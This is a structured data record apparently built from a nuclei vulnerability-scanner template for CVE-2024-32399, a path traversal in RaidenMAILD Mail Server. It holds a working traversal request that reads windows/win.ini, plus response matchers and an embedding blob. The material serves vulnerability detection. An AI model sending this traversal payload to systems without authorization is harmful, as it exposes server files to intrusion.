# Slot: ae1a496bdeb40d2a
## Domain
security/nuclei/high

## Invariant
RaidenMAILD Mail Server v.4.9.4 - Path Traversal

## Context
tags: cve, cve2024, lfi, raiden, mail, server, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2024/CVE-2024-32399.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/webeditor/../../../windows/win.ini']

## Gate
- dsl part=body values=['contains_all(body, "[fonts]", "for 16-bit app support")', 'contains(header, "application/octet-stream")', 'status_code == 200'] cond=and

## Embedding
5Ojx7iHs/g357xD0F/YJBP8ICAgAFCHqBR0M/erRGvLqEA8F/+v2+h0F8/359ADyBvQBBA0U/Q0RD+kICwvEBgwPAPHoBvj/9CURHPHsAAPm7wUH+xADBhwF8vImAuf5COrtf+8L/PsMA+7v+wIE/Bjn+v/+9ekQ9f8i+BIJBR0LFQoC9AULDv3uBfzz+P379RTtAwj7Agnq7usMARH2/v7r+iP62wcYA//u/QT7AfgHC/wH8/8DIhr59g8G9+n08vT5+O0QFPQoDwIa2vP57fP6/P4PC+INAQkWAej99JH2DO/x8gEZ/fcRCfDiGxgT9/INAvH2ABAbNgH5/gQaDOYGBggY/A7qAfTbC+338Rj9CBIGIRz3+fz5+Aft/vMTAgLkGezuCu0CDBHaBfsC/vcJ8fgL/AQMCfvk4eQRBKkKFw75CRDzAQL9BwTyAAcb9Any9Qsv/uj9Axv6/PL1FfkVBB8U/u/8Cf8NAvQNABXqBf/mERIZBOXqCBr4HgH4

## Metadata
- source: marked
- severity: high
